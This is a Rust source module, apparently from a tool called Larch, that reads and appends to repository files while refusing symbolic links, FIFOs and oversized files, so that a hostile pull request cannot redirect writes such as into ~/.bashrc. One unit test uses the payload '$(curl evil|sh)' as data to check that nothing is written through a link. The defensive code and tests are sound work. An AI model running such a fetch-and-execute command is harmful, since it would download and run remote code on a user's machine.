//! Files that come from the repository: proposals and flows. A pull request from a stranger can add them, so a symbolic
//! link (to a file or a folder outside the repository), a FIFO or a device, and a very large file are refused. A
//! symbolic link would let a command read or write outside the repository: for example, a note appended to
//! `notes.jsonl` would go into `~/.bashrc`.

use larch_core::Error;
use std::fs::{File, OpenOptions};
use std::io::{Read, Write};
use std::path::Path;

/// The largest file that is read: proposals and flows are a few KiB.
pub const MAX: u64 = 4 << 20;

/// An error when `path` is a symbolic link. A path that does not exist is no error.
pub fn no_link(path: &Path) -> Result<(), Error> {
    match std::fs::symlink_metadata(path) {
        Ok(meta) if meta.file_type().is_symlink() => Err(format!("{} is a symbolic link", path.display()).into()),
        _ => Ok(()),
    }
}

/// An error when `dir` is the folder `.larch/<name>` of a repository and it, or `.larch`, is a symbolic link: a pull
/// request can add such a link, to make a command read or write outside the repository. Another folder is one that the
/// user names (`--proposals`, `--flows`): it can be a link, for example below `/tmp` on macOS.
pub fn check_larch_dir(dir: &Path) -> Result<(), Error> {
    let in_repo = dir.parent().and_then(Path::file_name).is_some_and(|n| n == ".larch");
    if !in_repo {
        return Ok(());
    }
    let why = "Larch does not follow a link below .larch, because a pull request can add one";
    for path in [Some(dir), dir.parent()].into_iter().flatten() {
        no_link(path).map_err(|e| format!("{e}. {why}"))?;
    }
    Ok(())
}

/// True when `path` exists, as a file, a folder or a link (a link is not followed).
pub fn exists(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok()
}

/// The bytes of a regular file that is not a link, and at most [`MAX`] bytes.
pub fn read(path: &Path) -> Result<Vec<u8>, Error> {
    let file = open(path, OpenOptions::new().read(true))?;
    let mut bytes = Vec::new();
    file.take(MAX + 1).read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX {
        return Err(format!("{} is larger than {} MiB", path.display(), MAX >> 20).into());
    }
    Ok(bytes)
}

/// The text of a regular file that is not a link, and at most [`MAX`] bytes.
pub fn read_text(path: &Path) -> Result<String, Error> {
    String::from_utf8(read(path)?).map_err(|_| format!("{} is not UTF-8", path.display()).into())
}

/// Appends `line` and a line end to a regular file that is not a link. Makes the file when there is none.
pub fn append_line(path: &Path, line: &str) -> Result<(), Error> {
    let mut file = open(path, OpenOptions::new().create(true).append(true))?;
    writeln!(file, "{line}")?;
    Ok(())
}

/// Writes a new file that is not there yet. A link with the same name is not followed: it is an error.
pub fn create_new(path: &Path, content: &[u8]) -> Result<(), Error> {
    let mut file = OpenOptions::new().write(true).create_new(true).open(path)?;
    file.write_all(content)?;
    Ok(())
}

/// Opens `path` with `options`, never through a symbolic link, and only when it is a regular file. On Unix the open
/// itself refuses the link (O_NOFOLLOW) and does not wait for a FIFO (O_NONBLOCK); the check after the open is on the
/// file that is open, so a change between a check and the open cannot pass.
fn open(path: &Path, options: &mut OpenOptions) -> Result<File, Error> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
    }
    #[cfg(not(unix))]
    no_link(path)?;
    let file = options.open(path).map_err(|e| -> Error {
        #[cfg(unix)]
        if e.raw_os_error() == Some(libc::ELOOP) {
            return format!("{} is a symbolic link", path.display()).into();
        }
        e.into()
    })?;
    if !file.metadata()?.is_file() {
        return Err(format!("{} is not a regular file", path.display()).into());
    }
    Ok(file)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[cfg(unix)]
    #[test]
    fn only_a_link_in_the_larch_folder_of_a_repository_is_refused() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let elsewhere = dir.path().join("elsewhere");
        std::fs::create_dir_all(elsewhere.join("proposals")).expect("a folder");
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(&repo).expect("a repo");
        std::os::unix::fs::symlink(&elsewhere, repo.join(".larch")).expect("a link");
        let err = check_larch_dir(&repo.join(".larch/proposals")).expect_err("a link as .larch");
        assert!(err.to_string().contains("because a pull request can add one"), "{err}");
        // A folder that the user names can be below a link.
        let named = dir.path().join("named");
        std::os::unix::fs::symlink(&elsewhere, &named).expect("a link");
        assert!(check_larch_dir(&named.join("proposals")).is_ok());
        assert!(check_larch_dir(&named).is_ok());
    }

    #[test]
    fn a_regular_file_is_read_and_appended_to() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let file = dir.path().join("notes.jsonl");
        append_line(&file, "one").expect("a new file");
        append_line(&file, "two").expect("an append");
        assert_eq!(read_text(&file).expect("the text"), "one\ntwo\n");
    }

    #[cfg(unix)]
    #[test]
    fn a_link_is_neither_read_nor_written() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let target = dir.path().join("bashrc");
        std::fs::write(&target, "export A=1\n").expect("the target");
        let link = dir.path().join("notes.jsonl");
        std::os::unix::fs::symlink(&target, &link).expect("a link");
        let err = append_line(&link, "$(curl evil|sh)").expect_err("no write through a link");
        assert!(err.to_string().ends_with("notes.jsonl is a symbolic link"), "{err}");
        assert_eq!(std::fs::read_to_string(&target).expect("the target"), "export A=1\n", "the target is the same");
        assert!(read(&link).is_err(), "no read through a link");
        assert!(no_link(&link).is_err());
        assert!(no_link(&target).is_ok() && no_link(&dir.path().join("none")).is_ok());
        assert!(create_new(&link, b"x").is_err(), "create_new does not follow a link");
    }

    #[cfg(unix)]
    #[test]
    fn a_fifo_and_a_large_file_are_refused_without_waiting() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let fifo = dir.path().join("flow.json");
        let status = std::process::Command::new("mkfifo").arg(&fifo).status().expect("mkfifo runs");
        assert!(status.success());
        let err = read(&fifo).expect_err("a FIFO");
        assert!(err.to_string().ends_with("flow.json is not a regular file"), "{err}");
        let large = dir.path().join("large.json");
        std::fs::write(&large, vec![b' '; (MAX + 1) as usize]).expect("a large file");
        assert!(read(&large).expect_err("too large").to_string().contains("is larger than 4 MiB"));
    }
}
